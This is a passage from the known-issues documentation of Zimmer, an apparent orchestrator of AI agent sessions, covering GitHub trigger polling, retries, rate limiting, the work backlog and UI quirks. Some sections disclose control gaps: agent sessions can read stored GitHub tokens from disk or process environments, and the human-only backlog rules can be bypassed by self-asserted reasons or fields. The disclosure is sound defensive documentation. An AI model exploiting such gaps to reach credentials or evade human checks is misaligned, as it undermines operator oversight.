  or clocks more than a second apart, can make a removal read as older than it is. It then leaves
  the claim in place, and that re-add waits for the poller's grace or the orphaned-claim sweep.

See [Removing a label re-arms it](/sessions/triggers/#removing-a-label-re-arms-it).

### A `github_issue` exclusion label only works if it is on the issue at creation

`exclude_labels` keeps an issue from firing a `github_issue` condition, and it is evaluated by the
GitHub *search* — a `-label:` negation — not by filtering what the poller got back. The poller ticks
every minute, so an issue that is opened and then labelled a moment later can be seen and fired
before the label lands. The escape hatch is only reliable when the label is applied at creation:

```sh
gh issue create --label "hold issue work gate" --title "…" --body "…"
```

There is no compensating check — nothing re-reads a fired issue's labels afterwards, and a session
already spawned is not withdrawn.

The reverse direction — *removing* the label later — is unpredictable rather than simply bounded,
and the reason is worth knowing. The poller re-queries a 30-minute window behind its cursor
(`INDEX_LAG_GRACE`), and that cursor advances only when an issue actually **fires**; a tick that
returns nothing leaves it where it was. So the window trails the last fired issue, not wall-clock
time. Un-holding an issue re-exposes it whenever no *other* issue has fired past it since — which,
in a repo where the held issues are the only recent ones, can be days later. Once something else has
fired and dragged the cursor forward, the same issue is behind the window and un-holding it does
nothing. Neither outcome is announced. Treat un-holding as "may or may not fire" and open a fresh
issue when you actually want the gate.

### The stored `gh` login stays on disk after per-owner tokens are seeded

With per-owner GitHub tokens seeded (`app/services/github_tokens.rb`), Zimmer's own `git` and `gh`
stop using the stored `gh auth login` credential. The worker's calls all carry a `GH_TOKEN`, the
git helper never delegates to `gh`, and a session's `gh` runs with a login-free `GH_CONFIG_DIR`. The
file itself stays in `~/.config/gh` on the `gh_config` volume, though. Its OAuth token reaches every
organization the account belongs to, and any process on the worker can read it, including an agent
session that goes looking. The same goes for the full token map: sessions run as the worker's user,
so `/proc/<pid>/environ` of the worker or one of its children shows every `GH_TOKEN__*` (unless the
session runs under its own uid: [per-session uids](#per-session-uids-are-opt-in-and-claude-code-only)). Narrowing a
session to its owner's token is defense in depth, not isolation. Retiring the stored login closes the
first half. That belongs to the `tadasant-internal` root, which owns `.github/workflows/gh-auth-prod.yml`.

A related edge on the worker side: a `gh` call for an owner with no token of its own inherits the
default `GH_TOKEN` rather than running unauthenticated. That is deliberate, since unsetting it would
hand `gh` the stored login instead. The default fine-grained token cannot reach another owner's
private repositories, so the call still fails closed.

### The GitHub trigger poller needs a `gh` credential in the environment that runs it

`GithubTriggerPollerJob` runs on the **worker**, and shells out to `gh`. If that environment has no
`gh auth login` credential and no `GH_TOKEN`/`GITHUB_TOKEN`, the poller cannot search GitHub and every
`github_label`/`github_issue` trigger silently never fires. The poller detects this and skips the tick
with a single WARN rather than erroring per-condition — so the failure mode is "nothing happens", which
is quiet but easy to miss. Staging shipped without this credential, which is how the gap was found.

Check with `gh auth status` in the worker container; fix by providing a token to that environment.

The tick is skipped the same way when the preflight *cannot reach GitHub* — but the WARN then says so
rather than blaming the credential, and a `401` says "rotate this" rather than "provision one". The
three are distinguishable from a single log line; see [Triggers](/sessions/triggers/) for the states.
Nothing pages for any of them on the tick itself: the floor is still
`TriggerPollerLivenessCheckJob`'s stale heartbeat, which is up to 15 minutes.

### A timed-out GitHub search index skips the tick quietly, and the escalation needs Redis

When GitHub's search index times out it returns `incomplete_results: true` with a partial set.
Accepting that would corrupt the label poller's seen-set, so `GithubSearchService` re-runs the whole
search (0.5s, then 1.5s) and, if it is still short, the poller skips that condition for the tick with
a WARN. The next tick re-derives the whole seen-set, so this self-corrects — but for that minute the
condition is not polled and its trigger does not fire, with nothing in `#alerts` to say so. A
label added and removed inside that window is never seen at all.

The escalation for a degradation that does not clear is a per-condition consecutive-skip counter in
Redis (`GithubTriggerPollCadence#sweeps_before_alert`: 5 ticks at the default interval, 2 at 5 minutes or
more). It fails **quiet**, not loud: if the
cache is unreachable the streak can never be counted, so a sustained single-condition degradation
would page only if it were broad enough to stall the poller's heartbeat too. That direction is
deliberate — inventing a streak from a failed cache read would page for a Redis blip on the first
index timeout, which is the noise this exists to remove.

### Whether a failed GitHub search is retried is decided by reading `gh`'s error text

`GithubSearchService` re-runs a search whose request failed, so a transient GitHub blip stops paging
`#alerts` for a system that heals a second later. Whether a given failure qualifies is decided by
parsing the `gh` subprocess's stderr — the `(HTTP nnn)` suffix it appends to an API error, and the
wording of a 403 (rate limit, which clears, versus permission denial, which does not). None of that
is an API contract. If `gh` rewords its errors or stops printing the status code, a failure that
should fail fast gets retried instead: it waits ~4 seconds and then pages anyway, on that tick and
every tick after. The classification can therefore make a page *late*; it cannot make one *vanish*,
which is the direction the deny-list was chosen to be wrong in.

Three failures get no second chance, and only the first is about classification at all. A 4xx GitHub
attributes to the request (422, 404, a permission denial) and a `gh` usage error raise immediately,
as does a **rate limit** — transient, but never inside a 4-second budget, and retrying it would
spend more of the quota that caused it. So does a **hang**: a `gh` call killed at `REQUEST_TIMEOUT`
(15s) raises on the first attempt, because retrying would spend most of a one-minute tick on the
failure least likely to clear. A GitHub incident that stalls connections rather than refusing them
therefore still pages per tick, exactly as before.

### `BoundedSubprocess` does not bound starting the child

The deadline in `BoundedSubprocess.run` starts once the child is running its command. Before that, Ruby
waits for the new process to change directory and `exec`, with no limit. If the working directory or
the binary is on a filesystem that has stopped answering, the run waits until it answers. That wait can
freeze every thread in the process, not only the caller.

### `BoundedSubprocess` can still return a nil `Process::Status`, and every caller has to remember

`BoundedSubprocess.run` returns Open3's `wait_thr.value`, which is a `Process.detach` thread whose
`#value` is **`nil`** when the child pid was reaped elsewhere before the waiter's own `waitpid` ran
(`ECHILD`) — a race that can happen in the multi-threaded worker. A caller that then calls
`status.success?` on that nil crashes with `undefined method 'success?' for nil`.

Every consumer today reads the status through `SubprocessStatus.success?` /
`SubprocessStatus.describe_failure`, which treat nil as a failure (`REAPED_DESCRIPTION`) rather than
dereferencing it: `GithubSearchService`, `GitCloneService`, both `AirPrepareService` call sites, both
`CloneDiskGuard` call sites, and `McpPackageReinstallJob`. So the race is handled everywhere it can
currently occur.

What remains is that this is a **convention, not a guarantee**. The type `BoundedSubprocess` hands
back still admits nil, so the next caller written against it is one `status.success?` away from the
same `NoMethodError`, and nothing in the signature or the test suite will stop them. The durable fix
is to make `BoundedSubprocess` never hand back a nil status — normalising it into a status object
that reports failure — so callers cannot get it wrong rather than merely not getting it wrong today.

---

## API

### A sent-now follow-up whose interrupt raises can strand its attachments

`POST /api/v1/sessions/:id/follow_up` with `force_immediate` and inline attachments stages a message
that holds them, then interrupts. If the interrupt *raises* (rather than answering with a failed
result, which is how `Sessions::InterruptService` normally fails), `Sessions::InterruptWithFollowUp`
withdraws the message and re-raises. The caller cannot tell that withdrawal from a concurrent
interrupt that claimed the message, so it keeps the stored files, and they stay in the session's
storage with no message pointing at them. A failed *result* says which happened (`withdrawn?`) and
removes them. They go when the session is deleted.

### An interrupt in a turn's first seconds can lose what the prompt text does not carry

An interrupt that stops a session's first turn before the runtime has written its prompt down leaves
the prompt to be carried by the interrupting message's turn. Files and images attached to that first
prompt are not carried. If the interrupting turn also reaches its own spawn before the stopped job
has recorded that nothing was written, it reads the conversation as lost rather than never started,
and the first prompt is not carried either. The second case needs a turn to be set up faster than the
old process is stopped, which takes a few seconds at most.

A follow-up interrupted in the same window is put back in the queue when Zimmer cannot find it in the
transcript. For a runtime whose transcript Zimmer reads differently, that can deliver it twice.

### A message held at the spot gate does not stop an archive

A message that has left the queue and is parked on a timer, at the spot gate or on a clone retry, is
not counted by `Sessions::ArchiveGuard`. Archiving the session drops it with a warning on the session's
log and no refusal.

### Codex's own user-role scaffolding reads as the person's message

A Codex rollout carries some lines Codex wrote itself under the `user` role, such as
`<environment_context>` and `<recommended_plugins>`. Nothing on the line marks them as
machine-written. The web timeline, the plain-text export and `GET /api/v1/sessions/:id/conversation`
(and so the iOS app) all show them as user messages. Codex's `developer`-role instructions are
recognised and shown as runtime notices. See
[Who wrote this line](/sessions/transcripts/#who-wrote-this-line).

### A gateway timeout on a create still arrives as HTML, not as a JSON-RPC error

A request that outruns the reverse proxy's read timeout is answered by the **proxy**, not by Zimmer,
with its own `504 — Gateway Timeout` HTML page. An MCP client parsing that gets a parse failure
rather than a transport error it can classify, and there is no correlation id in it to match against
anything. Nothing in this application can change that: by the time the page is written, the app is
not in the conversation. The timeout value and the error-page format are deployment configuration —
the Caddy layer in front of the app — not application code.

What Zimmer does instead is remove the two reasons this mattered. The create is
[idempotent when you name the attempt](/extend/rest-api/#idempotency_key--making-the-create-safe-to-retry),
so a caller no longer has to *classify* the error to act on it — it retries with the same
`idempotency_key` and gets the session either way. And the create no longer does the O(lineage²)
provenance fan-out that put it near the timeout in the first place (see [Hierarchy and human
messages](/sessions/hierarchy-and-human-messages/)). A caller that passes no key is still exposed to
the original ambiguity, which is why the tool description tells it to search by title rather than
retry. Tracked in [#577](https://github.com/tadasant/zimmer/issues/577).

### Queue recovery mode is deliberately outside the health cooldown

`QueueRecoveryMode` (see [Queue recovery mode](/operate/background-jobs/#queue-recovery-mode)) is
Zimmer's escape hatch for a runaway job queue: it halts execution on `pollers`, `triggers`,
`inference`, `maintenance` and `default` for up to four hours. One thing about it is a choice rather
than an oversight, and it cuts against the grain of the section below.

None of its three surfaces sit behind `HealthActionCooldown`. That throttle **fails closed** when the
cache cannot enforce it, and an instance overloaded enough to need recovery mode is exactly the
instance whose Redis is least trustworthy — so the throttle would have locked the escape hatch, and
above all the way back out of it, precisely when it was needed. A halt is two row-writes and is
reversible; being unable to resume is not.

On the web dashboard, entering and exiting both answer without a credential, like every other
`/health` action (see [the web UI does not keep agent sessions out](#the-web-ui-does-not-keep-agent-sessions-out)).
The REST and MCP equivalents of both require an API key as usual, and MCP additionally gates on the
`health` tool group, which the `self_session` set injected into every agent session does not include.

Two knock-on effects worth knowing while the mode is on. Halting `pollers` also halts
`SystemHealthMonitorJob`, so the "Queue backlog critical" page stops firing — deliberate, since the
backlog is now the operator's own doing, but it means the mode's own enter/exit alerts are the only
signal. And enabling `config.good_job.enable_pauses` globally adds three `good_job_settings`
subqueries to every dequeue poll on all five schedulers; the table holds one row and is indexed on
`key`, but it is not nothing on a database already under the pressure of
[#329](https://github.com/tadasant/zimmer/issues/329).

### The only rate limit is on the health endpoints, and it needs a real cache

`HealthActionCooldown::COOLDOWN = 30.seconds` is the whole of Zimmer's rate limiting. It is keyed in
`Rails.cache` as `health_api_rate_limit:<action>:<digest of the API key>`, so it is per-caller — one
client's cleanup no longer locks everyone else out — and the raw key never lands in a cache key. All
three surfaces that can run these actions share that one object — the `/health` web dashboard,
`Api::V1::HealthController`, and the MCP `action_health` tool — so switching surfaces does not buy a
second run.

The web dashboard is the exception to "per caller", and unavoidably so. Its mutating actions take
no credential, so there is no key to fingerprint and every visitor lands in one shared anonymous
bucket: a global cooldown.

The cooldown is only as real as the store behind it, and it can be unreal in two ways. A null store
drops every write and misses every read. A **dead Redis** does the same thing without being a null
store: `:redis_cache_store` is configured with an `error_handler` that logs the exception and
swallows it, so `write` returns nil and `read` returns nil rather than raising. Either way a naive
limiter answers "not limited" forever. So the cooldown writes a canary to the store and checks what
came back, and **fails closed** when it cannot: the three mutating API endpoints return
`503 {"error": "Rate limiting unavailable"}`, the MCP tool raises `Rate limiting unavailable`, and
the dashboard's buttons refuse with a flash. All of them log it. `GET /api/v1/health` and the
dashboard page itself are unaffected — they have no cooldown to enforce.

The consequence to know: an instance whose Redis is down cannot run `cleanup_processes`,
`retry_sessions`, or `archive_old` on any surface. That is deliberate — a destructive maintenance
action that runs unthrottled is worse than one that does not run — but it is a hard stop, not a
degradation, and it arrives during a Redis outage, which is exactly when someone may be reaching for
those buttons.

**Holding a credential does not exempt a caller from the throttle.** The 503 above lands on an API
key and on the anonymous dashboard alike. No credential buys a way past a dead Redis.

Two things per-caller bucketing does *not* give you. It is not per-identity: API keys have names but
no owner, so the bucket separates keys, not people. And it raises the **aggregate** ceiling — the
total rate of destructive actions now scales with the number of valid keys, where one global bucket
capped it at one per 30 seconds for the whole instance. With a handful of keys that is the right
trade, but it is a trade, and minting a key on `/settings/api_keys` adds a bucket without a deploy.

Fixed in [#99](https://github.com/tadasant/zimmer/issues/99). The two consequences above are the trade
that fix made, not a defect left behind it.

### A hand-sent follow-up drops a parked prompt

A follow-up delivered straight to an idle session clears `Session::STALE_RETRY_METADATA_KEYS`
first. That is true of the web form, the REST and MCP `follow_up`, and an MCP App widget's send.
The set includes two keys that hold a prompt rather than a counter: `spot_queue_prompt`, the resume
prompt left by a deliberate park into the spot queue, and `auth_outage_undelivered_prompt`, the
prompt an auth-outage park was holding. If a follow-up reaches a session parked with one of them,
the follow-up runs and the parked prompt is gone. It is not re-queued and no log line names it.

It is cleared rather than kept because leaving the park record behind is worse: it keeps the session
matching `SpotSessionPause.paused?` or `AuthOutageParkService.parked_sessions` after it has been
resumed, so a sweep would resume it again later with the stale prompt. Re-queueing the parked prompt
as an `EnqueuedMessage` behind the follow-up would be the fix.

### A follow-up `goal` can set but never clear

`POST /api/v1/sessions/:id/follow_up` and the MCP `action_session` `follow_up` action apply a
non-blank `goal` to the session and treat a blank or omitted one as "leave the current goal alone".
There is deliberately no value that means "erase it" — the API has no way to distinguish a caller
who omitted the field from one who wants the goal gone, and silently clearing a session's stop
condition on every goal-less follow-up would be the worse failure. Clearing is
`PATCH /api/v1/sessions/:id` with `goal: ""`, or the `change_goal` action.

The HTML endpoint behind the web follow-up form reads a blank goal the other way: `params.key?(:goal)`
decides, so an *explicitly sent* empty string clears, and only an absent key preserves. That
divergence is latent rather than user-visible — `app/views/sessions/_follow_up_form.html.erb` renders
no goal field at all, so nothing in the shipped UI ever sends the key. The only web surface that
edits a goal alongside a message is the enqueued-message editor. A hand-crafted POST to the HTML
route is the one caller that can tell the two rules apart.

### The work backlog's "mechanical" and "human" claims are asserted, not verified

The [work backlog](/operate/work-backlog/) draws a line between what an agent may do to the queue
(append, pull, remove an item whose issue it found dead) and what only a human may (pin, hand-place,
remove by judgement, start an item as a `priority` session). The line is enforced by *absence* —
the human operations have no MCP tool — and by *vocabulary*: a pull may only remove an item with a
reason from a fixed list of observed facts (`issue_closed`, `issue_has_open_pr`,
`session_already_working`, `trust_failed`). Nothing on the server checks the fact. A connection
that carries `work_backlog` can remove any queued item by asserting `trust_failed`; the record
says which session did it, and that is the whole audit. Likewise `POST /api/v1/work_backlog_items`
defaults `added_by` to `human` and accepts any value, because the API key it authenticates is
shared by the fleet and establishes a caller, not a person — so the model's rule that an
issueless item needs a human behind it is one string away for any REST caller. The same
agent-login primitive the gate ledger's feedback boundary is waiting on ([#371](https://github.com/tadasant/zimmer/issues/371),
[#220](https://github.com/tadasant/zimmer/issues/220)) is what would make either claim verifiable.

The Issues page authenticates nobody either. **Remove** there takes a stranded or held row off the
backlog for good, which ends its share of the stranded-rows page, and records the removal as `human`
whoever sent the request. And if the session of a removed row is unarchived later, nothing puts the
row back, so that session is not counted in `in_flight`.

### Work stranded with no backlog row at all is invisible to the liveness re-check

[`WorkBacklog::LivenessSweep`](/operate/work-backlog/#when-a-row-leaves-the-queue-and-goes-nowhere)
re-checks rows that have left `queued` — a `started` row whose session ended, and a `removed` row
whose reason has expired. It reads the `work_backlog_items` table, so it can only ever see work
that has a row.

**Before 2026-08-29 the issue gate started sessions itself**, and the migration into this table
imported only `queued` items. Work started that way left no row, so an issue it dropped is
reachable by nothing here. `tadasant/zimmer#368` sat 37 days in exactly that state and was the
headline example of the problem — while being the one class the fix cannot reach. Those issues do
appear on [the Issues view](/operate/issues-view/) under "In GitHub, not on the queue", but
indistinguishably from work nobody has ever rated. Closing this needs a sweep over GitHub — open,
gate-cleared issues with no live row — rather than over the table.

**The re-check also cannot tell a finished issue from one with a deliberate remainder**, which is
why it re-queues nothing. A PR that merged without a closing keyword leaves the issue open whether
it finished the work or deliberately fixed part of it, and both land on `pr_merged_issue_open`.
Separating them means reading the PR's scope and the current code, per issue. The sweep records the
evidence; a human or an agent decides. A row appended with a `continuation` marker is the exception
(see [Issues that stay open by design](/operate/work-backlog/#issues-that-stay-open-by-design)),
and the marker has limits of its own:

- **Any merged PR that mentions the issue counts as the row's work.** The evidence is the issue's
  cross-reference timeline, which cannot tell a slice that came from the row's session apart from an
  unrelated PR that says "part of #321". If such a PR merges after the row left the queue, a
  `multi_slice` row is re-queued, or an `awaiting_recurrence` row resolves, even though the row's own
  session landed nothing. It cannot loop: each re-queue needs another merge after the new row starts.
- **An open PR is read first.** A `multi_slice` row with a merged slice and a quiet open PR reads
  `pr_stalled` and pages rather than queuing the next slice.
- **A row that already exists cannot be marked.** The marker is set on append, and an append on a
  key with a queued row writes nothing. Appending `awaiting_recurrence` on a stranded key queues a
  session for work that is done. Marking an existing row takes a post-deploy task, as zimmer#321 and
  zimmer#1463 got.

### A hold for a decision is voided by a change of verdict, not by every change

A [hold](/operate/work-backlog/#held-for-a-human-decision) records the row's `liveness_state` and
is void when the sweep records a different one. A moving open PR (`pr_open`) only suspends it. The
verdict is coarse, so some changes a human would call new evidence leave it the same. A second PR
that opens and merges on a `pr_merged_issue_open` row lands back on `pr_merged_issue_open`, so the
hold stays, whether that PR finished part of the work or only mentioned the issue. So does a new
comment on the issue, or a label change. The [decision digest](/operate/work-backlog/#the-decision-digest)
renews a hold on that same verdict, so no lapse ever flags such a change. What is left is the weekly
push, which still lists the row and its reason for a person to read.

The reverse also happens. A PR that only mentions a row held at `no_pr` turns it into
`pr_merged_issue_open` when it merges, and that voids the hold and re-pages the row although
nothing about the decision changed.

Both come from the same place: GitHub's cross-reference events cannot tell a mention from a partial
fix. Pinning the hold to the set of referencing PRs would catch the second merge, but it would also
void on every mention that merges, which is the false re-page
[#1420](https://github.com/tadasant/zimmer/issues/1420) was.

The hold's author is only as good as the connection. Over MCP it is stamped from the session on the
connection. Over REST, `acting_session_id` is self-declared, as it is everywhere on that surface.
From the Issues page it is `human`, which records that it came through the browser, not who used it.

### Stranded reads outside the Issues view lag by up to a sweep pass

`liveness_state` is written only by the hourly sweep. The [Issues view](/operate/issues-view/)
drops a stranded row whose issue its live GitHub snapshot shows closed. `get_work_backlog status:
"stranded"`, the REST index, `counts.stranded`, the `stranded` filter on `/supervisor`, and the
sweep's own alert have no snapshot to check against, so an issue closed since the last pass is still
counted there until the next one. The alert is computed straight after a pass, so its reading is
the freshest of these. That is at most an hour while
fewer than `MAX_EXAMINED_PER_SWEEP` (200) rows are unsettled. Past that the unsettled rows
round-robin too, and the lag grows with the population. Re-check the issue before acting on a
row, which the tool's description already asks.

Settled rows (`issue_closed`, `superseded`) are re-checked only with the budget left after every
unsettled row. So a closed issue that is **reopened** waits for that leftover budget before it can
read as stranded again, and while 200 or more rows are unsettled there is no leftover budget at all. Until then it still shows under "In GitHub, not on the queue", because
nothing claims it.

---

## Hardcoded values that shouldn't be

### An added model is only checked against the CLI's bundled list

A model can be added to a runtime's catalog from Settings → Models, the REST API or the
`manage_models` MCP tool, with no deploy (see
[Adding a model without a deploy](/sessions/runtimes/#adding-a-model-without-a-deploy)). What Zimmer
cannot do is prove the installed CLI will run it:

- **Claude Code ids are not checked against the CLI.** The CLI has no model list, so a mistyped
  alias that passes the shape rules is saved and fails on the session's first turn.
- **An unlisted Codex or Pi id is a warning, not an answer.** The check reads the model list bundled
  with the pinned CLI, offline. A model released after that CLI is missing from the list and may
  still work, because both CLIs pass an unknown id to the provider. So the check can only refuse it
  until the caller says to add it anyway, and then the first turn decides. A Pi id whose provider Pi
  does not know is refused the same way. If it is added anyway, the session almost always fails before
  its first turn, naming the model.
- **The stored answer ages.** `cli_listed` and `cli_version` record the check when the model was
  added. A deploy that bumps the CLI does not re-run it, so the badge keeps naming the old version
  until the model is removed and added again. An `inference-gateway/` id is the exception: its badge
  follows the gateway's current list.
- **A Pi id for a provider Zimmer has no key variable for is unchecked.** Pi only lists a provider
  whose key resolves, and the placeholder key is named from Pi's provider table
  (`ModelCatalogCliCheck::PI_KEY_VARIABLES`, else `<PROVIDER>_API_KEY`). Cloudflare's two providers
  also need an account id to list anything, so their ids are always unchecked. The check does tell
  these apart from a provider Pi has never heard of, which it refuses.

Adding a runtime, changing a built-in model, a runtime's fallback default, or the quota probe's
`messages_api_id` is a change to `ModelCatalog::MODELS` and a deploy.

The quota-probe half of the issue is fixed. `QuotaCheckService::PROBE_MODEL` is looked up from the
catalog's `haiku` entry (its `messages_api_id`, `claude-haiku-4-5`), and `ModelCatalogTest` fails
on a dated snapshot in the catalog and on a Claude model version in any Ruby literal elsewhere under
`app/`, `config/` or `lib/`. See [Models](/sessions/runtimes/#models).

Tracked in [#85](https://github.com/tadasant/zimmer/issues/85).

### The X consent finishes by paste until its callback is registered with X by hand

The X consent flow runs from `/supervisor`
([how](/auth/mcp-oauth/#x-twitter-is-minted-from-supervisor)), and it can finish on its own only when
X redirects to Zimmer's callback, `https://<APP_HOST>/supervisor/x_oauth/callback`. X accepts only
redirect URIs registered on the X app, and the one the `ao-x-mcp-server` app has registered is
`http://localhost:8080/callback`. So that is the default for `X_OAUTH_REDIRECT_URI`, and on that
default the operator's browser lands on a page nothing serves and the operator pastes its URL back
into the panel.

**Registering the hosted callback is a manual step on X's developer portal**; there is no API for it.
Once it is registered, setting `X_OAUTH_REDIRECT_URI` to it removes the paste. Setting the variable to
an unregistered URI fails at X's consent screen with an opaque error. `XOauthBootstrap` sends the
variable on both the consent request and the token exchange, as X requires
([#104](https://github.com/tadasant/zimmer/issues/104)).

---

## Live call cues

- **Nobody has judged the cues by ear on a road.** Their pitch, level and pace are chosen and tested
  as numbers (`LiveCue`, `lib/live_cues.js`). No CI job plays them through a speaker, a car or an echo
  canceller.
- **A word started right on a cue can lose its first moment.** The microphone is sent as silence
  while a cue sounds (`LiveCueGate`), so the first moment of speech goes to the gate. The cue stops
  once turn detection hears the rest.
- **The iOS working cue ends at the relay's timeout.** `HTTPTransport` sets no timeout, so a tool
  call whose response stays silent for URLSession's default 60 seconds fails on the phone and sounds
  *failed*, though the tool may still finish on the server. The browser's relay has no such limit.
- **The web dock can play a cue over the end of a reply.** `lib/live_cues.js` does not know how much
  of a reply is left, so a *failed* cue due at `response.done` can overlap the last of the audio. The
  phone waits it out (`LiveAudioEngine.replyRemaining`).
- **Background work has no cue.** A session finishing during a call sends the client nothing.

## UI

Open issues:

- [#14](https://github.com/tadasant/zimmer/issues/14) Dashboard actions do full page reloads
  (restart/refresh/archive/pause explicitly opt out of Turbo). Lost scroll position, collapsed sections
  spring open, the drawer closes.

Also:

- **[Your board](/sessions/board-v2/)'s own category controls reload it.** Snooze, Rename, Create and
  Delete on a category reload the page you use them on; other open boards follow without a reload.
  **Uncategorized** cannot be collapsed or
  reordered: it is always the first group. It is not paginated: it draws up to 500 cards in one
  page, where the flat views page at 50, so a very large board is a heavy page.

- **On the [iOS app](/extend/ios-app/), [Your board](/sessions/board-v2/) manages only placement.**
  A phone moves sessions between categories, collapses and wakes them; creating, renaming,
  deleting, reordering, snoozing and backlogging categories are on the web board and MCP. A collapse
  tapped while a board read is already out can show the old state until the next read, about 15
  seconds later.

- The [iOS app](/extend/ios-app/) sends every photo from the library as a JPEG, so an animated
  GIF arrives as its first frame and a lossless screenshot as a lossy one. Attach the file from
  *Choose Files* instead to send its bytes as they are.

- **The chat-bubble Quick Router's Harness and Model lists go stale for the rest of a Turbo session, and it is the surface that rejects a stale value.** The `#chat-bubble` element is `data-turbo-permanent`, so the panel — including the option lists and the `Default (…)` labels the Advanced accordion renders — is carried across every Turbo navigation from the full page load that built it. An operator who adds or removes a model on Settings → Models, or changes Settings → **Default runtime** / **Default model**, leaves every already-open tab's popout offering the old list until that tab is reloaded; the dashboard's two copies of the same accordion re-render per visit and do not have this problem. The consequence is sharper on the popout than it would be elsewhere, because `chat_bubble` answers a value its picker should not have offered with a `422` rather than falling back the way `quick_prompt` does — so a user can pick a model that was valid when the tab loaded and be refused. Both `422` messages therefore say to reload the page, which is the fix. The panel's other server-derived limits (`Session::PROMPT_MAX_LENGTH`, the image and file caps) have always gone stale the same way; this is the first one that rejects.
- **Retrying a queued message can queue it twice.** A message queued from the composer (`lib/optimistic_queue.js`) that fails with *The server could not be reached* or *The server did not confirm it* may have been committed anyway — the connection dropped after the write, or a database retry redirected. **Retry** on its failed row posts it again with no idempotency key, so the queue can end up holding two copies; delete the extra one.
- **Nothing in the web UI puts a session to sleep.** The "Pause Until" control that did — a time
  preset, a datetime picker, and a "Spot Queue" choice, on the session card, the detail header and
  the phone sheet — was removed because it read as a third confusing pause beside **Pause** and the
  board's **Snooze until…**, which mean different things. Sleeping a session until a wall-clock time
  is now `wake_me_up_later`, and parking one in the spot queue is `action_session`'s
  `pause_into_spot_queue` — both MCP/REST only, so a human with only a browser cannot do either.
  Snoozing a card is **not** a substitute: it hides the card and never touches the session. Waking
  one is narrower than it looks, too: **Start now** resumes a spot-queue park but *refuses* a session
  asleep on a wall-clock wake (`Sessions::StartNow` treats an armed wake as outranking the queue),
  and **Restart** is offered only for a `failed` or `needs_input` session, which a sleeping (`waiting`) one is not. The route that works is cancelling the wake at **/triggers**; a **follow-up** sent from the session page is delivered but leaves the wake armed, so it adds to the wait rather than ending it.
- **The Ranked view inserts and removes rows live, but still never re-sorts them.** `/?view=ranked`
  sends two kinds of message. A status change replaces one element per row — the status pill — and
  nothing else, because the row also holds a precedence the user may be mid-edit on and a position
  SortableJS may be dragging. A membership change (a session created, a status moved, a scheduling
  class changed) sends an envelope instead: the session's filterable facts plus its row inside an
  inert `<template>`, which the page judges against its own filters. So a new session does appear in
  the right section at its precedence position, a promote or demote elsewhere does move the row
  between Priority and Spot, and a trashed row leaves a page filtered to live work while *staying*,
  relabelled "Trashed", on a page whose operator ticked "Archived" to look at the trash. What still
  does not happen: the queue is never re-sorted when someone else changes a precedence, and a row is
  never inserted into a page narrowed by a search, an agent-root filter or a genesis filter — the
  client cannot evaluate those three for a session it has never rendered, so it declines rather than
  guessing. Removal stays sound under all of them, because a row on screen already matched them and
  neither a status nor a class change can alter that. Three safety rules cost a little more
  freshness: deliveries are held while a row is being dragged and applied on drop, a row holding
  focus or a half-typed value is never moved or removed, and a section already at its 200-row cap
  takes no insert. All of it is corrected by a reload, and by the reopen backfill: both lists are
  `data-live-region="sync"`, so a page whose socket died is reconciled against a fresh render on
  reconnect.
- **A failed session's card footer wraps onto two lines on a narrow phone.** The row seats the PR
  control on the left and the ⋮ / Trash / View group on the right. The grid gives a card 400px
  wherever the content column can spare it, and the column's own width where it cannot — 288px at a
  320px viewport ([#803](https://github.com/tadasant/zimmer/issues/803)) — so the row runs from
  256px there to 352px at `sm:` and above. Collapsing a multi-PR control to a single trigger
  ([#607](https://github.com/tadasant/zimmer/issues/607)) bought that row enough slack for the
  ordinary case, but not for a **failed** session, which carries an extra Restart button: the action
  group alone is 237px, and the whole row needs 286px with no PR control and 333px with one. So a
  failed session with a PR wraps below a ~385px card, and one without a PR wraps only at a 320px
  viewport. It is cosmetic — nothing overflows, the card just grows a line — and closing it means
  changing what the action group renders.
- Notes autosave as you type (a 1.5s debounce) and flush again on disconnect via a keepalive
  `fetch`. The disconnect flush is best-effort, so an abrupt close can drop the last sub-debounce
  keystrokes — not the note.
- The Turbo circuit breaker stops UI updates for 60 seconds when it trips (`THRESHOLD = 5`,
  `RESET_TIME = 60`). A polled "Live updates paused" banner says so while it lasts, but the updates
  dropped during the window are gone — the page catches up on its next reload, not retroactively.
  ([#86](https://github.com/tadasant/zimmer/issues/86))
- While [push is off](/operate/reaching-the-operator/), an ordinary `needs_input` alerts nobody unless
  the agent sends the DM it is told to send. Zimmer does not check that it did. A DM sent and never
  confirmed by Slack is not retried, so it can be lost.
- Push notifications don't work on anything without the Push API (iOS Safari outside standalone PWA).
- Reopening the installed PWA no longer reloads the page — Zimmer backfills the regions broadcasts
  target instead of navigating (see [Lifecycle](/sessions/lifecycle/#the-reopen-backfill)) — but
  there is a case Zimmer genuinely cannot stop. iOS discards a backgrounded standalone PWA's web
  view under memory pressure, and that relaunch is a cold start: a fresh navigation before any of
  Zimmer's JavaScript exists to intervene. So a reopen after a *short* absence keeps your place,
  and a reopen after iOS has reclaimed the web view does not. What survives either way is the
  follow-up composer's text: it autosaves to `localStorage` as you type (a 300ms debounce, flushed
  immediately on `visibilitychange`/`pagehide`) and is restored on load. Scroll position and
  expanded panels survive the backfill but not the cold start.
- The backfill recovers what broadcasts target and nothing else, and three surfaces are knowingly
  outside it. A session detail loaded into the dashboard's drawer is not in a fresh render of the
  dashboard, so its regions are not backfilled — `cable-reconnect` restores live updates there, but
  content broadcast into the drawer during the gap is only recovered by reopening it. Subagent
  accordions are replace targets nested inside timeline rows, and the backfill treats a row it
  already has as already current, so subagent progress stays as it was until a real navigation. And
  the notification badge is a lazily-loaded `<turbo-frame>`: replacing it with the server's copy
  would blank it and re-fetch, so it is left alone and its count is stale until the next broadcast.
- A session opened from the dashboard can [paint from a prefetched copy](/sessions/lifecycle/#the-dashboard-prefetches-what-view-opens)
  up to two minutes old. The page catches up within a second or two of opening, but only in the
  regions marked `data-live-region` — anything else on the detail body stays as it was prefetched
  until the next broadcast or a reload. The prefetch has been verified in Chromium (drawer, phone
  visit and new tab all served from the HTTP cache); Safari's HTTP cache follows the same rules,
  but it has not been driven in Safari or on an iPhone.
- A prefetched session page can be read from the browser's cache for up to two minutes without the
  server checking the sign-in. Signing out in that browser clears the cache (`Clear-Site-Data`), but
  **Sign out everywhere** cannot reach the other browsers' caches, and neither does a sign-in cookie
  simply expiring. Safari's support for the `"cache"` directive has not been checked.
- Changing the viewport across the `sm` breakpoint does not re-plan the prefetch: rows prefetched as
  drawer bodies are not fetched as full pages until the next sweep.
- Prefetching moves the server's share of opening a session off the click, not the browser's.
  Parsing and rendering the ~230 KB detail body — about half of it the phone joystick and the
